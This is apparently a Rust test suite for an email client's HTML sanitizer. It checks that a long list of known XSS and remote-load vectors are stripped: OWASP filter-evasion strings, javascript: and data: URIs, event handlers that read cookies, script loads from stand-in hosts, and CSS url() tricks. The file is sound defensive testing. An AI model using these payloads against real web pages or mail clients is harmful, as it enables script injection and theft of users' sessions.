//! Known XSS and remote-load vectors (OWASP filter evasion cheat sheet, mutation XSS,
//! CSS loads). None of the dangerous constructs may survive, in either remote-content mode.

mod common;

use common::{assert_safe, sanitize_allowed, sanitize_blocked};

const VECTORS: &[&str] = &[
    "<script>alert(1)</script>",
    "<SCRIPT SRC=http://xss.example/xss.js></SCRIPT>",
    "<SCRIPT/XSS SRC=\"http://xss.example/xss.js\"></SCRIPT>",
    "<<SCRIPT>alert(\"XSS\");//\\<</SCRIPT>",
    "<SCRIPT SRC=http://xss.example/xss.js?< B >",
    "<SCRIPT SRC=//xss.example/.j>",
    "</TITLE><SCRIPT>alert(\"XSS\");</SCRIPT>",
    "<IMG SRC=\"javascript:alert('XSS');\">",
    "<IMG SRC=javascript:alert('XSS')>",
    "<IMG SRC=JaVaScRiPt:alert('XSS')>",
    "<IMG SRC=`javascript:alert(\"RSnake says, 'XSS'\")`>",
    "<IMG \"\"\"><SCRIPT>alert(\"XSS\")</SCRIPT>\">",
    "<IMG SRC=# onmouseover=\"alert('xxs')\">",
    "<IMG SRC= onmouseover=\"alert('xxs')\">",
    "<IMG onmouseover=\"alert('xxs')\">",
    "<IMG SRC=/ onerror=\"alert(String.fromCharCode(88,83,83))\"></img>",
    "<img src=x onerror=\"&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041\">",
    "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>",
    "<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>",
    "<IMG SRC=\"jav\tascript:alert('XSS');\">",
    "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">",
    "<IMG SRC=\"jav&#x0A;ascript:alert('XSS');\">",
    "<IMG SRC=\"jav&#x0D;ascript:alert('XSS');\">",
    "<IMG SRC=\" &#14;  javascript:alert('XSS');\">",
    "<IMG SRC=\"`<javascript:alert>`('XSS')\"",
    "<IMG DYNSRC=\"javascript:alert('XSS')\">",
    "<IMG LOWSRC=\"javascript:alert('XSS')\">",
    "<IMG SRC='vbscript:msgbox(\"XSS\")'>",
    "<img src=x:alert(alt) onerror=eval(src) alt=0>",
    "<img srcset=\"https://t.example/a.png 1x, javascript:alert(1) 2x\">",
    "<img src=\"//t.example/x.png\">",
    "<a onmouseover=\"alert(document.cookie)\">xxs link</a>",
    "<a href=\"javascript:alert(1)\">x</a>",
    "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
    "<a href=\"javas&#99;ript:alert(1)\">x</a>",
    "<a href=\"  javascript:alert(1)\">x</a>",
    "<a href=\"javascript&colon;alert(1)\">x</a>",
    "<a href=\"java&Tab;script:alert(1)\">x</a>",
    "<a href=\"\u{1}javascript:alert(1)\">x</a>",
    "<a href=\"vbscript:msgbox(1)\">x</a>",
    "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">x</a>",
    "<a href=\"https://ok.example/\" ping=\"https://track.example/ping\">x</a>",
    "<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(\"XSS\")>",
    "<BODY ONLOAD=alert('XSS')>",
    "<BODY BACKGROUND=\"javascript:alert('XSS')\">",
    "<INPUT TYPE=\"IMAGE\" SRC=\"javascript:alert('XSS');\">",
    "<isindex type=image src=1 onerror=alert(1)>",
    "<BGSOUND SRC=\"javascript:alert('XSS');\">",
    "<BR SIZE=\"&{alert('XSS')}\">",
    "<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">",
    "<LINK REL=\"stylesheet\" HREF=\"http://xss.example/xss.css\">",
    "<META HTTP-EQUIV=\"Link\" Content=\"<http://xss.example/xss.css>; REL=stylesheet\">",
    "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert('XSS');\">",
    "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=data:text/html base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K\">",
    "<BASE HREF=\"javascript:alert('XSS');//\">",
    "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>",
    "<IFRAME SRC=# onmouseover=\"alert(document.cookie)\"></IFRAME>",
    "<iframe src=http://xss.example/scriptlet.html <",
    "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\"></iframe>",
    "<FRAMESET><FRAME SRC=\"javascript:alert('XSS');\"></FRAMESET>",
    "<TABLE BACKGROUND=\"javascript:alert('XSS')\">",
    "<TABLE><TD BACKGROUND=\"javascript:alert('XSS')\">",
    "<OBJECT TYPE=\"text/x-scriptlet\" DATA=\"http://xss.example/scriptlet.html\"></OBJECT>",
    "<object data=\"javascript:alert(1)\">",
    "<embed src=\"javascript:alert(1)\">",
    "<EMBED SRC=\"data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=\" type=\"image/svg+xml\" AllowScriptAccess=\"always\"></EMBED>",
    "<img src=\"data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=\">",
    "<svg/onload=alert('XSS')>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><a xlink:href=\"javascript:alert(1)\"><text y=\"20\">x</text></a></svg>",
    "<svg><image href=\"https://t.example/a.png\"/></svg>",
    "<svg><style><img src=x onerror=alert(1)></style></svg>",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<math><mi xlink:href=\"javascript:alert(1)\">x</mi></math>",
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "<template><img src=x onerror=alert(1)></template>",
    "<textarea><script>alert(1)</script></textarea>",
    "<title><img src=x onerror=alert(1)></title>",
    "<xmp><img src=x onerror=alert(1)></xmp>",
    "<noembed><img src=x onerror=alert(1)></noembed>",
    "<noframes><img src=x onerror=alert(1)></noframes>",
    "<plaintext><img src=x onerror=alert(1)>",
    "<form action=\"https://t.example/collect\"><button formaction=javascript:alert(1)>X</button><input name=a value=b></form>",
    "<details open ontoggle=alert(1)>",
    "<video poster=\"https://t.example/p.png\"><source src=\"https://t.example/v.mp4\" onerror=\"alert(1)\"></video>",
    "<audio src=x onerror=alert(1)>",
    "<!--[if gte IE 4]><SCRIPT>alert('XSS');</SCRIPT><![endif]-->",
    "<!--<img src=\"--><img src=x onerror=alert(1)//\">",
    "<STYLE>li {list-style-image: url(\"javascript:alert('XSS')\");}</STYLE><UL><LI>XSS</br>",
    "<STYLE>@import'http://xss.example/xss.css';</STYLE>",
    "<STYLE>@im\\port'\\ja\\vasc\\ript:alert(\"XSS\")';</STYLE>",
    "<STYLE>BODY{-moz-binding:url(\"http://xss.example/xssmoz.xml#xss\")}</STYLE>",
    "<STYLE TYPE=\"text/javascript\">alert('XSS');</STYLE>",
    "<STYLE>.XSS{background-image:url(\"javascript:alert('XSS')\");}</STYLE><A CLASS=XSS></A>",
    "<STYLE type=\"text/css\">BODY{background:url(\"javascript:alert('XSS')\")}</STYLE>",
    "<style>*{x:expression(alert(1))}</style>",
    "<style>@import url(//t.example/x.css);</style>",
    "<style>@font-face{font-family:x;src:url(https://t.example/f.woff)}</style>",
    "<style>p{background:url(https://t.example/a.png)}</style>",
    "<style>p{background:u\\72l(https://t.example/a.png)}</style>",
    "<style></style><img src=x onerror=alert(1)></style>",
    "<style>p{content:'</style><script>alert(1)</script>'}</style>",
    "<IMG STYLE=\"xss:expr/*XSS*/ession(alert('XSS'))\">",
    "exp/*<A STYLE='no\\xss:noxss(\"*//*\");xss:ex/*XSS*//*/*/pression(alert(\"XSS\"))'>",
    "<XSS STYLE=\"xss:expression(alert('XSS'))\">",
    "<XSS STYLE=\"behavior: url(xss.htc);\">",
    "<DIV STYLE=\"background-image: url(javascript:alert('XSS'))\">",
    "<DIV STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028.1027\\0058.1053\\0053\\0027\\0029'\\0029\">",
    "<DIV STYLE=\"background-image: url(&#1;javascript:alert('XSS'))\">",
    "<DIV STYLE=\"width: expression(alert('XSS'));\">",
    "<div style=\"background:url(//t.example/x.png)\">",
    "<div style=\"list-style:url(https://t.example/a.png)\">",
    "<div style=\"cursor:url(https://t.example/c.cur),auto\">",
    "<div style=\"content:url(https://t.example/c.png)\">",
    "<div style=\"border-image:url(https://t.example/b.png) 30\">",
    "<div style=\"mask:url(https://t.example/m.svg)\">",
    "<div style=\"background:image-set('https://t.example/a.png' 1x)\">",
    "<div style=\"--x:url(https://t.example/a.png);background:var(--x)\">",
    "<div style=\"background:src('https://t.example/a.png')\">",
    "<img src=\"https://t.example/a.png\" style=\"behavior:url(#default#time2)\">",
    "<div data-stoke-host=\"bank.example\" data-stoke-placeholder=\"blocked\">spoof</div>",
    "<a href=\"https://evil.example/\" data-stoke-host=\"bank.example\">spoof</a>",
    "<img src=\"stoke-remote://localhost/1\"><img src=\"stoke-att://localhost/secret\">",
    "<div style=\"background:url(stoke-remote://localhost/1)\">",
    "<a href=\"stoke-att://localhost/1\">x</a>",
    "<a href=\"file:///etc/passwd\">x</a>",
    "<img src=\"cid:x\" onerror=\"alert(1)\">",
    "<img src=\"data:text/html;base64,PHNjcmlwdD4=\">",
    "<img src=\"data:image/png;base64,AAAA\" onload=\"alert(1)\">",
    "<a href=\"https://ok.example/\" target=\"_top\">x</a>",
    "<div id=\"x\" class=\"y\" title=\"&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;\">z</div>",
    "\"><script>alert(1)</script>",
    "';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//\";alert(String.fromCharCode(88,83,83))//\"; alert(String.fromCharCode(88,83,83))//--></SCRIPT>\">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>",
];

/// Attribute values and text are escaped (`<` becomes `&lt;`), so a tag opener in the raw
/// output is a real element. Event handlers and URL schemes are checked structurally by
/// `assert_safe`, since their text may legitimately appear inside an escaped attribute value.
fn check_text_free_of_markup(html: &str) {
    let lower = html.to_ascii_lowercase();
    for needle in [
        "<script",
        "<iframe",
        "<object",
        "<embed",
        "<svg",
        "<math",
        "<form",
        "<input",
        "<meta",
        "<base",
        "<link",
        "<frame",
        "<template",
        "<noscript",
        "<textarea",
        "<title",
        "<style><",
        "xss.example",
    ] {
        assert!(!lower.contains(needle), "{needle:?} survived in {html}");
    }
}

#[test]
fn no_vector_survives_with_remote_content_blocked() {
    for vector in VECTORS {
        let out = sanitize_blocked(vector).html;
        assert_safe(&out);
        check_text_free_of_markup(&out);
        assert!(
            !out.contains("t.example") || out.contains("href=\"https://t.example"),
            "remote host leaked: {vector} -> {out}"
        );
    }
}

#[test]
fn no_vector_survives_with_remote_content_allowed() {
    for vector in VECTORS {
        let (result, _) = sanitize_allowed(vector);
        assert_safe(&result.html);
        check_text_free_of_markup(&result.html);
    }
}

#[test]
fn vectors_inside_a_realistic_document_are_also_removed() {
    let mut doc = String::from(
        "<!DOCTYPE html><html><head><meta charset=utf-8><title>x</title></head><body><table><tr><td>",
    );
    for vector in VECTORS {
        doc.push_str(vector);
        doc.push_str("<p>between</p>");
    }
    doc.push_str("</td></tr></table></body></html>");
    let out = sanitize_blocked(&doc).html;
    assert_safe(&out);
    check_text_free_of_markup(&out);
}

#[test]
fn sender_markers_cannot_be_spoofed() {
    let out = sanitize_blocked(
        "<div data-stoke-host=\"bank.example\" data-stoke-placeholder=\"blocked\">spoof</div>",
    )
    .html;
    assert_eq!(out, "<div>spoof</div>");
    let out = sanitize_blocked(
        "<a href=\"https://evil.example/\" data-stoke-host=\"bank.example\">x</a>",
    )
    .html;
    assert!(out.contains("data-stoke-host=\"evil.example\""), "{out}");
    assert!(!out.contains("bank.example"), "{out}");
}

#[test]
fn app_scheme_urls_from_the_sender_are_dropped() {
    let (result, _) = sanitize_allowed(
        "<img src=\"stoke-remote://localhost/1\"><img src=\"stoke-att://localhost/x\">",
    );
    assert!(!result.html.contains("src="), "{}", result.html);
    assert_eq!(
        result
            .html
            .matches("data-stoke-placeholder=\"missing\"")
            .count(),
        2
    );
}
